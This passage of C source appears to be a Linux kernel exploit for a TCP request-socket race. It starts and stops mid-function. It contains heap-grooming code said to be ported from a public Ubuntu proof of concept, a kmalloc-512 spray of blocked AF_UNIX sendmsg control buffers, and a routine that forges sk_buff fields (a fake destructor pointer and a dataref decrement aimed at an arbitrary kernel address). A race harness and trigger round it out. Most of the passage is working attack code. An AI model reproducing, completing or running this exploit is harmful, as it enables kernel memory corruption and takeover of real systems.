			(pl->t_extra1 && pl->t_extra0) ?
			(double)(pl->t_extra1 - pl->t_extra0) / 1000.0 : -1.0);
	if (diag) {
		unsigned int s1 = 0, o1 = 0, s2 = 0, o2 = 0;
		unsigned long long a1 = 0, u1 = 0, a2 = 0, u2 = 0;
		read_full(vfd, &s1, &o1, &a1, &u1);
		if (!self_lane)
			read_full(ql.child_fd, &s2, &o2, &a2, &u2);
		fprintf(stderr,
			"  lanes-diag victim-ch st=%u ooo=%u ack=%llu un=%llu | q-ch st=%u ooo=%u ack=%llu un=%llu\n",
			s1, o1, a1, u1, s2, o2, a2, u2);
	}
	info_err = read_ooo(vfd, &ooo);
	if (info_err)
		fprintf(stderr, "[%u] read_ooo failed: %s\n", attempt,
			strerror(info_err));
	gate = ooo != 0 && vl.final_error == 0 &&
	       (self_lane || ql.final_error == 0);
	if (gate) {
		{
			uint64_t dl = deadline_ms(BARRIER_TIMEOUT_MS);
			while (!atomic_load(&old.done)) {
				if (stopping() || mono_ns() >= dl) {
					err = ETIMEDOUT;
					goto done;
				}
				relax_cpu();
			}
		}
		if (atomic_load(&old.error)) {
			err = atomic_load(&old.error);
			goto done;
		}
		pthread_join(ot, NULL); started_o = false; joined_o = true;
		post_err = read_ooo(vfd, &ooo_after);
		/* The filter can run asynchronously after send() returns, so
		 * the child (and its purge) may land well after old.done.
		 * Watch the receive memory until it clears. */
		{
			uint64_t wr = mono_ns();
			mem_err = read_mem(vfd, &rmem, &backlog);
			while (!mem_err && rmem != 0 && !stopping() &&
			       mono_ns() - wr < 50000000ULL) {
				relax_cpu();
				mem_err = read_mem(vfd, &rmem, &backlog);
			}
			if (!mem_err && rmem == 0)
				out->rmem_clear_us = (mono_ns() - wr) / 1000;
		}
		gate = post_err == 0 && ooo_after != 0 && mem_err == 0 &&
		       rmem == 0 && backlog == 0;
		if (gate &&
		    set_opt(vfd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200)) {
			err = EIO;
			goto done;
		}
	}
	if (diag >= 1 && old.fd >= 0) {
		/* Classify the old P segment's fate.  RST + CLOSE means the
		 * morph beat the TCP_NEW_SYN_RECV state check; ESTABLISHED
		 * with no ACK means the check passed but queue_add saw the
		 * listener already converted (our window); ESTABLISHED with
		 * the payload acknowledged means the child was queued
		 * normally, i.e. the morph came too late. */
		struct tcp_info oti;
		socklen_t otl = sizeof oti;
		int oso = 0;
		socklen_t osl = sizeof oso;
		busy_wait_us(5000);
		memset(&oti, 0, sizeof oti);
		if (getsockopt(old.fd, IPPROTO_TCP, TCP_INFO, &oti, &otl) == 0)
			fprintf(stderr,
				"  old-diag st=%u acked=%llu unacked=%llu",
				oti.tcpi_state,
				(unsigned long long)oti.tcpi_bytes_acked,
				(unsigned long long)oti.tcpi_unacked);
		else
			fprintf(stderr, "  old-diag info_err=%d", errno);
		if (getsockopt(old.fd, SOL_SOCKET, SO_ERROR, &oso, &osl) == 0)
			fprintf(stderr, " soerr=%d\n", oso);
		else
			fprintf(stderr, " soerr_err=%d\n", errno);
	}
	if (started_spy && !joined_spy) {
		uint64_t sdl = deadline_ms(100);

		atomic_store(&spy.cancel, 1);
		if (!wait_one(&spy.done, sdl))
			fprintf(stderr, "  spy join timeout\n");
		pthread_join(spt, NULL);
		started_spy = false;
		joined_spy = true;
		if (spy_v && old.t_send0)
			fprintf(stderr,
				"  spy rmem_at=%.1f ooo_at=%.1f zero_at=%.1f bl_at=%.1f max_rmem=%u e=%d\n",
				spy.t_rmem ? (double)(spy.t_rmem - old.t_send0) / 1000.0 : -1.0,
				spy.t_ooo ? (double)(spy.t_ooo - old.t_send0) / 1000.0 : -1.0,
				spy.t_zero ? (double)(spy.t_zero - old.t_send0) / 1000.0 : -1.0,
				spy.t_bl ? (double)(spy.t_bl - old.t_send0) / 1000.0 : -1.0,
				spy.max_rmem, spy.err);
	}
	if (started_spin && !joined_spin) {
		char c = 'x';

		if (!spin_woken) {
			sp.t_wake = mono_ns();
			if (write(spfd[1], &c, 1) == 1)
				spin_woken = true;
		}
		(void)wait_one(&sp.done, deadline_ms(500));
		pthread_join(spt_spin, NULL);
		started_spin = false;
		joined_spin = true;
		if (diag && old.t_send0)
			fprintf(stderr,
				"  spin wake=%.1f start=%.1f end=%.1f hold_us=%.1f e=%d\n",
				sp.t_wake ? (double)(sp.t_wake - old.t_send0) / 1000.0 : -1.0,
				sp.t_start ? (double)(sp.t_start - old.t_send0) / 1000.0 : -1.0,
				sp.t_end ? (double)(sp.t_end - old.t_send0) / 1000.0 : -1.0,
				sp.t_start ? (double)(sp.t_end - sp.t_start) / 1000.0 : -1.0,
				sp.err);
	}
	if (spfd[0] >= 0) { close(spfd[0]); spfd[0] = -1; }
	if (spfd[1] >= 0) { close(spfd[1]); spfd[1] = -1; }
	out->victim_fd = vfd;
	out->q_fd = q_out;
	out->old_fd = old.fd;
	out->attempt = attempt;
	out->ooo = ooo;
	out->ooo_after = ooo_after;
	fprintf(stderr,
		"[%u] ooo=%u after=%u rmem=%u backlog=%u vl=%d ql=%d l=%d v=%d inflight=%d send_us=%.1f gate=%d t(m0=%.1f m1=%.1f c1=%.1f v1=%.1f done=%.1f ce=%d est_v=%.1f est_q=%.1f rmem_us=%llu retry=%u)\n",
		attempt, ooo, ooo_after, rmem, backlog, vl.final_error,
		ql.final_error, pl->l_before_v, pl->v_done,
		pl->peer_inflight_at_v, (double)old.send_ns / 1000.0, (int)gate,
		(double)out->morph_delta_ns / 1000.0,
		(double)(out->morph_delta_ns + out->morph_ns) / 1000.0,
		(double)(pl->t_conn1 - old.t_send0) / 1000.0,
		(double)(pl->t_v1 - old.t_send0) / 1000.0,
		(double)(old.t_send1 - old.t_send0) / 1000.0,
		vl.first_connect_errno,
		(double)(vl.t_est - old.t_send0) / 1000.0,
		(double)(ql.t_est - old.t_send0) / 1000.0,
		(unsigned long long)out->rmem_clear_us,
		old.send_retries);
	if (old.t_send0) {
		if (out->err_wake_ns)
			fprintf(stderr,
				"  err-wake t=%.1f poll_us=%.1f morph_end_us=%.1f ev=0x%x\n",
				(double)(out->err_wake_ns - old.t_send0) / 1000.0,
				(double)(out->err_wake_ns - out->err_poll_ns) / 1000.0,
				(double)(out->err_wake_ns - old.t_send0 -
					 out->morph_delta_ns - out->morph_ns) / 1000.0,
				out->err_events);
		else
			fprintf(stderr, "  err-wake none ev=0x%x\n",
				out->err_events);
	}
	if (diag >= 2 && old.t_send0)
		fprintf(stderr,
			"  obs ooo_at=%.1f est_at=%.1f freq0=%llu\n",
			ooo_at ? (double)(ooo_at - old.t_send0) / 1000.0 : -1.0,
			est_at ? (double)(est_at - old.t_send0) / 1000.0 : -1.0,
			(unsigned long long)old.freq_after);
	if (gate)
		return 0;
	err = EAGAIN;
done:
	if (started_v && !joined_v) {
		atomic_store(&vl.cancel, 1);
		atomic_store(&vl.go, 1);
		pthread_join(vt, NULL);
	}
	if (started_q && !joined_q) {
		atomic_store(&ql.cancel, 1);
		atomic_store(&ql.go, 1);
		pthread_join(qt, NULL);
	}
	if (started_spy && !joined_spy) {
		atomic_store(&spy.cancel, 1);
		atomic_store(&spy.go, 1);
		pthread_join(spt, NULL);
		joined_spy = true;
	}
	if (started_o && !joined_o) {
		atomic_store(&old.cancel, 1);
		atomic_store(&old.go, 1);
		pthread_join(ot, NULL);
	}
	if (started_spin && !joined_spin) {
		char c = 'x';

		if (!spin_woken) {
			sp.t_wake = mono_ns();
			if (write(spfd[1], &c, 1) == 1)
				spin_woken = true;
		}
		(void)wait_one(&sp.done, deadline_ms(500));
		pthread_join(spt_spin, NULL);
		started_spin = false;
		joined_spin = true;
	}
	if (spfd[0] >= 0) { close(spfd[0]); spfd[0] = -1; }
	if (spfd[1] >= 0) { close(spfd[1]); spfd[1] = -1; }
	/* Keep hazardous fds open; the caller decides when to close. */
	out->victim_fd = vfd;
	out->q_fd = q_out;
	out->old_fd = old.fd;
	out->attempt = attempt;
	out->ooo = ooo;
	out->ooo_after = ooo_after;
	if (morphed)
		return -EAGAIN;
	return err ? err : -EAGAIN;
}

/* ------------------------------------------------------------------ */
/* Guard / reclaim choreography (ported from the public Ubuntu PoC).  */

#define GUARD_COUNT 1648U
#define PRE_GUARD_COUNT 1008U
#define FIRST_DRAIN_COUNT 448U
#define RC_CPU_COUNT 4U
#define RC_PER_CPU 140U
#define RC_REMOTE 65U
#define RC_LOCAL 75U
#define DEFER_SETTLE_US 1000U
#define PRE_SPRAY_PER_CPU 616U
#define PRE_SPRAY_TOTAL (PRE_SPRAY_PER_CPU * RC_CPU_COUNT)
#define SPRAY_PER_CPU 308U
#define SPRAY_TOTAL (SPRAY_PER_CPU * RC_CPU_COUNT)
#define SPRAY_ALL (PRE_SPRAY_TOTAL + SPRAY_TOTAL)

struct guard_pair {
	int tx;
	int rx;
};

static struct guard_pair g_guards[GUARD_COUNT];
static int g_listener = -1;
static unsigned int g_pairs_made;
static int g_reclaim_cpus[RC_CPU_COUNT];
static uint64_t fake_target;
static uint64_t fake_value;
static unsigned int fake_users;
static uint64_t fake_destructor;

static int guard_listener_open(struct sockaddr_in *address)
{
	struct sockaddr_in local;
	socklen_t length = sizeof(local);
	int fd, one = 1, e;

	fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	e = set_opt(fd, SOL_SOCKET, SO_REUSEADDR, one);
	if (e) { close(fd); return -e; }
	memset(&local, 0, sizeof(local));
	local.sin_family = AF_INET;
	local.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(fd, (struct sockaddr *)&local, sizeof(local)) != 0) {
		e = errno; close(fd); return -e;
	}
	if (listen(fd, 256) != 0) {
		e = errno; close(fd); return -e;
	}
	if (getsockname(fd, (struct sockaddr *)&local, &length) != 0) {
		e = errno; close(fd); return -e;
	}
	g_listener = fd;
	*address = local;
	return 0;
}

static int guard_pair_create(unsigned int index,
			     const struct sockaddr_in *address)
{
	struct guard_pair *pair = &g_guards[index];
	int fd, rx, e;

	fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	e = set_opt(fd, IPPROTO_TCP, TCP_NODELAY, 1);
	if (e) { close(fd); return -e; }
	if (connect(fd, (const struct sockaddr *)address,
		    sizeof(*address)) != 0) {
		e = errno; close(fd); return -e;
	}
	rx = accept4(g_listener, NULL, NULL, SOCK_CLOEXEC);
	if (rx < 0) { e = errno; close(fd); return -e; }
	e = set_opt(rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (e) { close(fd); close(rx); return -e; }
	pair->tx = fd;
	pair->rx = rx;
	g_pairs_made++;
	return 0;
}

static int guard_establish_all(const struct sockaddr_in *address)
{
	unsigned int i;
	int e;

	for (i = 0; i < GUARD_COUNT; i++) {
		e = guard_pair_create(i, address);
		if (e)
			return e;
	}
	return 0;
}

static int guard_wait_held(unsigned int first, unsigned int end)
{
	uint64_t deadline = deadline_ms(5000U);
	unsigned int i;

	for (i = first; i < end; i++) {
		for (;;) {
			struct tcp_info information;
			socklen_t size = sizeof(information);
			int queued = 0;

			memset(&information, 0, sizeof(information));
			if (ioctl(g_guards[i].rx, FIONREAD, &queued) != 0)
				return -errno;
			if (getsockopt(g_guards[i].tx, IPPROTO_TCP, TCP_INFO,
				       &information, &size) != 0)
				return -errno;
			if (queued == 1 && information.tcpi_unacked == 0)
				break;
			if (stopping() || mono_ns() >= deadline)
				return -ETIMEDOUT;
			sched_yield();
		}
	}
	return 0;
}

static int guard_arm_range(unsigned int first, unsigned int end)
{
	unsigned int i;
	int e;

	for (i = first; i < end; i++) {
		unsigned char byte = (unsigned char)i;

		e = send_once(g_guards[i].tx, &byte, sizeof(byte));
		if (e)
			return -e;
	}
	return guard_wait_held(first, end);
}

static int guard_drain_one(unsigned int index)
{
	uint64_t deadline = deadline_ms(2000U);
	unsigned char byte;

	for (;;) {
		ssize_t received = recv(g_guards[index].rx, &byte,
					sizeof(byte), MSG_DONTWAIT);

		if (received == 1)
			return 0;
		if (received < 0 && (errno == EINTR || errno == EAGAIN ||
				     errno == EWOULDBLOCK)) {
			if (stopping() || mono_ns() >= deadline)
				return -ETIMEDOUT;
			sched_yield();
			continue;
		}
		return received < 0 ? -errno : -ECONNRESET;
	}
}

static int guard_drain_range(unsigned int first, unsigned int end)
{
	unsigned int i;
	int e;

	for (i = first; i < end; i++) {
		e = guard_drain_one(i);
		if (e)
			return e;
	}
	return 0;
}

static int guard_drain_reverse(unsigned int first, unsigned int end)
{
	unsigned int i;
	int e;

	for (i = end; i > first; i--) {
		e = guard_drain_one(i - 1U);
		if (e)
			return e;
	}
	return 0;
}

static int guard_reclaim_reserved(void)
{
	unsigned int i;
	int e;

	for (i = 0; i < RC_CPU_COUNT; i++) {
		unsigned int first = PRE_GUARD_COUNT -
			(i + 1U) * RC_PER_CPU;
		unsigned int end = first + RC_PER_CPU;
		unsigned int remote_first = end - RC_REMOTE;
		unsigned int donor = (i + 1U) % RC_CPU_COUNT;

		e = pin_cpu(g_reclaim_cpus[donor]);
		if (e)
			return -e;
		e = guard_drain_reverse(remote_first, end);
		if (e)
			return e;
	}
	{
		int sleep_result;
		do {
			sleep_result = usleep(DEFER_SETTLE_US);
		} while (sleep_result != 0 && errno == EINTR && !stopping());
		if (sleep_result != 0)
			return -errno;
	}
	for (i = 0; i < RC_CPU_COUNT; i++) {
		unsigned int first = PRE_GUARD_COUNT -
			(i + 1U) * RC_PER_CPU;
		unsigned int end = first + RC_LOCAL;

		e = pin_cpu(g_reclaim_cpus[i]);
		if (e)
			return -e;
		e = guard_drain_reverse(first, end);
		if (e)
			return e;
	}
	return 0;
}

/* ------------------------------------------------------------------ */
/* kmalloc-512 spray: block AF_UNIX sendmsg with a 512-byte cmsg so   */
/* the syscall's sock_kmalloc control buffer stays allocated.  Every  */
/* sender owns a dgram socketpair whose peer queue is never read;     */
/* the sender's write memory is filled first, so the blocking sendmsg */
/* stops in sock_wait_for_wmem before it can allocate any skb.        */

static int spray_fds[SPRAY_ALL];
static int spray_peers[SPRAY_ALL];
static pthread_t spray_threads[SPRAY_ALL];
struct spray_arg {
	unsigned int index;
	int cpu;
	unsigned int pre;
};
static struct spray_arg spray_args[SPRAY_ALL];
static atomic_int spray_ready;
static atomic_int spray_pre_go;
static atomic_int spray_post_go;
static atomic_int spray_pre_entered;
static atomic_int spray_post_entered;
static atomic_int spray_pre_returned;
static atomic_int spray_post_returned;
static pid_t spray_tids[SPRAY_ALL];

static int spray_futex_wait(atomic_int *word, int expected)
{
	int r;

	do {
		r = (int)syscall(SYS_futex, (int *)word, FUTEX_WAIT_PRIVATE,
				 expected, NULL, NULL, 0);
	} while (r < 0 && errno == EINTR);
	return r;
}

static void build_fake_half(unsigned char *control, unsigned int base,
			    uint64_t target, uint32_t value,
			    uint32_t users, uint64_t destructor,
			    unsigned int fclone)
{
	if (destructor != 0) {
		*(uint64_t *)(control + base + 0x18) = target - 0xe8;
		*(uint64_t *)(control + base + 0x60) = destructor;
		control[base + 0x7e] = (unsigned char)(fclone << 2);
		*(uint64_t *)(control + base + 0xd0) = 0;
		*(uint32_t *)(control + base + 0xe0) = value;
	} else {
		/*
		 * Data-only decrement: release_data() takes the cloned
		 * branch and atomically subtracts one from
		 * shinfo->dataref, where shinfo == skb->head + skb->end.
		 * Point it at target - 0x20 so dataref lands on target.
		 * The result must be nonzero or release_data() would
		 * continue into the free path.
		 */
		*(uint64_t *)(control + base + 0xd0) = target - 0x20;
		*(uint32_t *)(control + base + 0xcc) = 0;
		control[base + 0x7e] = (unsigned char)((fclone << 2) | 1);
	}
	*(uint32_t *)(control + base + 0xe4) = users;
}

static void *spray_thread(void *opaque)
{
	struct spray_arg *argument = opaque;
	unsigned int index = argument->index;
	atomic_int *go = argument->pre ? &spray_pre_go : &spray_post_go;
	atomic_int *entered = argument->pre ? &spray_pre_entered :
					     &spray_post_entered;
	atomic_int *returned = argument->pre ? &spray_pre_returned :
					      &spray_post_returned;
	unsigned char payload[512];
	unsigned char control[512];
	struct iovec iov;
	struct msghdr message;

	if (argument->cpu >= 0)
		pin_cpu(argument->cpu);
	spray_tids[index] = (pid_t)syscall(SYS_gettid);
	atomic_fetch_add(&spray_ready, 1);
	while (atomic_load_explicit(go, memory_order_acquire) == 0) {
		if (spray_futex_wait(go, 0) < 0 && errno != EAGAIN)
			break;
	}

	memset(control, 0, sizeof(control));
	*(uint64_t *)(control + 0) = sizeof(control);
	*(uint32_t *)(control + 8) = 0xdead;
	*(uint32_t *)(control + 12) = 0;
	if (fake_target != 0) {
		build_fake_half(control, 0x00, fake_target,
				(uint32_t)fake_value, fake_users,
				fake_destructor, 1);
		build_fake_half(control, 0xf0, fake_target,
				(uint32_t)fake_value, fake_users,
				fake_destructor, 2);
		*(uint32_t *)(control + 0x1e0) = 2;
	} else {
		*(uint32_t *)(control + 0x1d4) = fake_users;
	}

	memset(payload, 'S', sizeof(payload));
	memset(&message, 0, sizeof(message));
	iov.iov_base = payload;
	iov.iov_len = sizeof(payload);
	message.msg_iov = &iov;
	message.msg_iovlen = 1;
	message.msg_control = control;
	message.msg_controllen = sizeof(control);

	atomic_fetch_add(entered, 1);
	(void)sendmsg(spray_fds[index], &message, 0);
	atomic_fetch_add(returned, 1);
	return NULL;
}

static int spray_prepare(void)
{
	pthread_attr_t attributes;
	unsigned char filler[256];
	unsigned int i;
	int sndbuf = 1024;

	memset(filler, 'F', sizeof(filler));
	pthread_attr_init(&attributes);
	pthread_attr_setstacksize(&attributes, 64 * 1024);
	for (i = 0; i < SPRAY_ALL; i++) {
		int cpu = g_reclaim_cpus[i % RC_CPU_COUNT];
		int sv[2], e;
		unsigned int attempt;

		e = pin_cpu(cpu);
		if (e) {
			pthread_attr_destroy(&attributes);
			return -e;
		}
		if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0,
			       sv) != 0) {
			e = errno;
			pthread_attr_destroy(&attributes);
			return -e;
		}
		if (setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf,
			       sizeof(sndbuf)) != 0) {
			e = errno;
			close(sv[0]);
			close(sv[1]);
			pthread_attr_destroy(&attributes);
			return -e;
		}
		/*
		 * Fill the sender's write memory until the peer queue can
		 * not take more.  The peer is never read, so the later
		 * blocking sendmsg sleeps in sock_wait_for_wmem before
		 * allocating an skb: it holds only the 512-byte control
		 * buffer copied from userspace.
		 */
		for (attempt = 0; attempt < 64; attempt++) {
			ssize_t sent = send(sv[0], filler, sizeof(filler),
					    MSG_DONTWAIT);

			if (sent == (ssize_t)sizeof(filler))
				continue;
			if (sent < 0 && (errno == EAGAIN ||
					 errno == EWOULDBLOCK))
				break;
			{
				int saved = sent < 0 ? errno : EIO;
				close(sv[0]);
				close(sv[1]);
				pthread_attr_destroy(&attributes);
				return -saved;
			}
		}
		if (attempt == 64) {
			close(sv[0]);
			close(sv[1]);
			pthread_attr_destroy(&attributes);
			return -EAGAIN;
		}
		{
			ssize_t sent = send(sv[0], filler, sizeof(filler),
					    MSG_DONTWAIT);
			if (!(sent < 0 && (errno == EAGAIN ||
					   errno == EWOULDBLOCK))) {
				close(sv[0]);
				close(sv[1]);
				pthread_attr_destroy(&attributes);
				return -EIO;
			}
		}
		spray_fds[i] = sv[0];
		spray_peers[i] = sv[1];
		spray_args[i].index = i;
		spray_args[i].cpu = cpu;
		spray_args[i].pre = i < PRE_SPRAY_TOTAL;
		e = pthread_create(&spray_threads[i], &attributes,
				   spray_thread, &spray_args[i]);
		if (e) {
			close(sv[0]);
			close(sv[1]);
			pthread_attr_destroy(&attributes);
			return -e;
		}
	}
	pthread_attr_destroy(&attributes);
	{
		uint64_t deadline = mono_ns() + 20ULL * 1000000000ULL;
		while (atomic_load(&spray_ready) < SPRAY_ALL) {
			if (stopping() || mono_ns() >= deadline)
				return -ETIMEDOUT;
			usleep(1000);
		}
	}
	return 0;
}

static void spray_release(atomic_int *go)
{
	atomic_store_explicit(go, 1, memory_order_release);
	(void)syscall(SYS_futex, (int *)go, FUTEX_WAKE_PRIVATE,
		      INT_MAX, NULL, NULL, 0);
}

static int spray_wait_entered(atomic_int *entered, unsigned int wanted,
			      unsigned int timeout_ms)
{
	uint64_t deadline = mono_ns() + (uint64_t)timeout_ms * 1000000ULL;

	while ((unsigned int)atomic_load(entered) < wanted) {
		if (stopping() || mono_ns() >= deadline)
			return -ETIMEDOUT;
		usleep(1000);
	}
	return 0;
}

/*
 * The entered counter proves every thread passed the gate and called
 * sendmsg().  Wait until the whole range is asleep (the sendmsg wait is
 * interruptible; a thread still blocked in readdir is not counted).
 */
static int spray_wait_settled(unsigned int first, unsigned int end,
			      unsigned int timeout_ms)
{
	uint64_t deadline = mono_ns() + (uint64_t)timeout_ms * 1000000ULL;

	while (mono_ns() < deadline) {
		unsigned int sleeping = 0;
		unsigned int i;

		for (i = first; i < end; i++) {
			char path[64];
			char buffer[512];
			char *close_paren;
			ssize_t length;
			int fd;

			snprintf(path, sizeof(path), "/proc/self/task/%d/stat",
				 (int)spray_tids[i]);
			fd = open(path, O_RDONLY | O_CLOEXEC);
			if (fd < 0)
				continue;
			length = read(fd, buffer, sizeof(buffer) - 1);
			close(fd);
			if (length <= 0)
				continue;
			buffer[length] = '\0';
			close_paren = strrchr(buffer, ')');
			if (close_paren && close_paren[1] == ' ' &&
			    (close_paren[2] == 'S' || close_paren[2] == 'D'))
				sleeping++;
		}
		if (sleeping == end - first)
			return 0;
		usleep(5000);
	}
	return -ETIMEDOUT;
}

static int old_main(int argc, char **argv)
{
	struct sock_filter *filter;
	struct round_result held[MAX_ATTEMPTS];
	unsigned int attempts = MAX_ATTEMPTS, held_n = 0, i;
	bool gate_hit = false;
	int old_cpu = 0, morph_cpu = 4, v_cpu = 2, q_cpu = 3;
	int err;

	if (argc > 1)
		attempts = (unsigned int)strtoul(argv[1], NULL, 0);
	if (argc > 2)
		port_base = (unsigned int)strtoul(argv[2], NULL, 0);
	if (attempts > MAX_ATTEMPTS)
		attempts = MAX_ATTEMPTS;
	setvbuf(stdout, NULL, _IOLBF, 0);
	setvbuf(stderr, NULL, _IOLBF, 0);
	install_signals();
	global_deadline_ns = mono_ns() + 180ULL * 1000000000ULL;
	alarm(180);
	if (argc > 3)
		race_delay_us = (unsigned int)strtoul(argv[3], NULL, 0);
	if (argc > 4)
		lead_ns = strtoull(argv[4], NULL, 0);
	if (argc > 5)
		hot_n = (unsigned int)strtoul(argv[5], NULL, 0);
	if (argc > 6)
		hot_mode = (unsigned int)strtoul(argv[6], NULL, 0);
	if (argc > 7)
		p_payload = (unsigned int)strtoul(argv[7], NULL, 0);
	if (argc > 8)
		diag = (int)strtoul(argv[8], NULL, 0);
	if (argc > 9)
		old_presleep_us = (unsigned int)strtoul(argv[9], NULL, 0);
	if (hot_mode == 1 && p_payload < 20064)
		p_payload = 32768;
	if (p_payload > 65536)
		p_payload = 65536;
	if (p_payload < 64)
		p_payload = 64;
	filter = build_filter();
	if (!filter) {
		fprintf(stderr, "filter build failed\n");
		return 1;
	}
	fprintf(stderr,
		"delay_us=%u lead_ns=%llu base=%u cbpflen=%u hot=%u mode=%u plen=%u sleep_us=%u\n",
		race_delay_us, (unsigned long long)lead_ns, port_base,
		filter_len, hot_n, hot_mode, p_payload, old_presleep_us);
	for (i = 1; i <= attempts && !stopping(); i++) {
		struct round_result rr;
		err = run_round(filter, i, old_cpu, morph_cpu, v_cpu, q_cpu, &rr);
		if (err == 0) {
			gate_hit = true;
			/* Make the gate round slot 0 so the trigger targets it. */
			held[0] = rr;
			held_n = 1;
			printf("GATE attempt=%u victim=%d q=%d old=%d ooo=%u after=%u\n",
			       rr.attempt, rr.victim_fd, rr.q_fd, rr.old_fd,
			       rr.ooo, rr.ooo_after);
			break;
		}
		if (rr.victim_fd >= 0) {
			held[held_n++] = rr;
			if (held_n >= MAX_ATTEMPTS)
				break;
		}
	}
	printf("done gate=%d held=%u\n", (int)gate_hit, held_n);
	if (!gate_hit)
		return 2;
	/* Gate hit: wait for SIGUSR1 before applying the stale purge. */
	for (;;) {
		if (trigger_requested) {
			struct sockaddr unspec = { .sa_family = AF_UNSPEC };
			printf("TRIGGER connect(AF_UNSPEC) on victim=%d\n",
			       held[0].victim_fd);
			err = connect(held[0].victim_fd, &unspec, sizeof unspec);
			printf("TRIGGER returned %d errno=%d (%s)\n", err,
			       err ? errno : 0, err ? strerror(errno) : "ok");
			trigger_requested = 0;
			break;
		}
		pause();
	}
	for (;;)
		pause();
	return 0;
}

struct rx_probe {
	int fd;
	int cpu;
	unsigned int attempts;
	atomic_int seq;
	int error;
	uint64_t t_first[64];
	ssize_t got[64];
};

static void *rx_probe_thread(void *opaque)
{
	struct rx_probe *p = opaque;
	unsigned char buf[65536];
	unsigned int i;

	p->error = pin_cpu(p->cpu);
	if (p->error) {
		atomic_store(&p->seq, (int)p->attempts);
		return NULL;
	}
	for (i = 0; i < p->attempts; i++) {
		struct pollfd pfd = { .fd = p->fd, .events = POLLIN };
		int r = poll(&pfd, 1, 2000);
		ssize_t n;

		if (r <= 0) {
			p->error = r == 0 ? ETIMEDOUT : errno;
			break;
		}
		p->t_first[i] = mono_ns();
		n = recv(p->fd, buf, sizeof buf, MSG_DONTWAIT);
		p->got[i] = n;
		atomic_store(&p->seq, (int)i + 1);
	}
	atomic_store(&p->seq, (int)p->attempts);
	return NULL;
}

struct child_probe {
	int fd;
	int cpu;
	atomic_int done;
	uint64_t t_accept;
	int child_fd;
	int error;
};

static void *child_accept_thread(void *opaque)
{
	struct child_probe *p = opaque;

	p->error = pin_cpu(p->cpu);
	if (p->error) {
		atomic_store(&p->done, 1);
		return NULL;
	}
	while (!stopping()) {
		int c = accept4(p->fd, NULL, NULL,
				SOCK_NONBLOCK | SOCK_CLOEXEC);

		if (c >= 0) {
			p->t_accept = mono_ns();
			p->child_fd = c;
			break;
		}
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR) {
			p->error = errno;
			break;
		}
		relax_cpu();
	}
	atomic_store(&p->done, 1);
	return NULL;
}

/* Calibration only: no morph, so the listener accepts the child that the
 * old request's data packet creates.  This measures when the child really
 * appears relative to old.t_send0. */
static int child_time_probe(const struct sock_filter *filter,
			    unsigned int rounds, int old_cpu, int q_cpu)
{
	struct sockaddr_in6 vaddr;
	struct old_arg old;
	struct child_probe cp;
	pthread_t ot, at;
	unsigned int i;
	int err = 0;

	if (rounds > 64)
		rounds = 64;
	for (i = 0; i < rounds; i++) {
		uint16_t vport = (uint16_t)(port_base + 1000U + i);
		bool started_o = false, started_a = false;

		memset(&cp, 0, sizeof cp);
		cp.fd = -1;
		cp.child_fd = -1;
		/* main() is pinned to q_cpu too; sharing a CPU stretches
		 * accept_us to whole scheduler ticks and hides the filter
		 * cost.  Keep the poller on its own CPU. */
		cp.cpu = (q_cpu + 1) % 6;
		if (cp.cpu == old_cpu)
			cp.cpu = (cp.cpu + 1) % 6;
		memset(&old, 0, sizeof old);
		old.fd = -1;
		old.cpu = old_cpu;
		cp.fd = make_victim(filter, filter_len, vport, &vaddr);
		if (cp.fd < 0) {
			err = -cp.fd;
			printf("CHILD_PROBE victim_err=%d\n", err);
			break;
		}
		if (pthread_create(&at, NULL, child_accept_thread, &cp)) {
			err = EAGAIN;
			close(cp.fd);
			break;
		}
		started_a = true;
		old.port = ntohs(vaddr.sin6_port);
		if (pthread_create(&ot, NULL, old_thread, &old)) {
			err = EAGAIN;
			goto next;
		}
		started_o = true;
		if (!wait_one(&old.ready, deadline_ms(BARRIER_TIMEOUT_MS)) ||
		    atomic_load(&old.error)) {
			err = atomic_load(&old.error) ?
			      atomic_load(&old.error) : ETIMEDOUT;
			goto next;
		}
		atomic_store(&old.go, 1);
		if (!wait_one(&old.armed, deadline_ms(BARRIER_TIMEOUT_MS))) {
			err = ETIMEDOUT;
			goto next;
		}
		{
			uint64_t dl = deadline_ms(BARRIER_TIMEOUT_MS);
			while (!atomic_load(&old.done) && !stopping() &&
			       mono_ns() < dl)
				relax_cpu();
		}
		{
			uint64_t dl = deadline_ms(BARRIER_TIMEOUT_MS);
			while (!atomic_load(&cp.done) && !stopping() &&
			       mono_ns() < dl)
				relax_cpu();
		}
		printf("CHILD_PROBE [%u] send_us=%.1f accept_us=%.1f child=%d err=%d old_err=%d\n",
		       i + 1, (double)old.send_ns / 1000.0,
		       cp.t_accept ?
		       (double)(cp.t_accept - old.t_send0) / 1000.0 : -1.0,
		       cp.child_fd, cp.error, atomic_load(&old.error));
next:
		if (started_o) {
			atomic_store(&old.cancel, 1);
			atomic_store(&old.go, 1);
			pthread_join(ot, NULL);
		}
		if (started_a) {
			pthread_join(at, NULL);
			if (cp.child_fd >= 0)
				close(cp.child_fd);
			close(cp.fd);
		}
		if (old.fd >= 0)
			close(old.fd);
		if (err)
			break;
	}
	return err;
}

static int filter_timing_probe(const struct sock_filter *filter,
			       unsigned int rounds)
{
	struct sockaddr_in6 addr, bound;
	socklen_t alen = sizeof bound;
	struct rx_probe p;
	unsigned char pdata[65536];
	pthread_t rt;
	unsigned int i;
	int lfd = -1, cfd = -1, sfd = -1, err = 0, one = 1;

	if (rounds > 64)
		rounds = 64;
	fill_pdata(pdata);

	memset(&addr, 0, sizeof addr);
	addr.sin6_family = AF_INET6;
	addr.sin6_addr = in6addr_loopback;
	addr.sin6_port = 0;
	lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0) { err = errno; goto out; }
	if (rp_hot_n &&
	    setsockopt(lfd, SOL_SOCKET, SO_REUSEPORT, &one, sizeof one)) {
		err = errno;
		goto out;
	}
	if (bind(lfd, (struct sockaddr *)&addr, sizeof addr) ||
	    listen(lfd, 8) ||
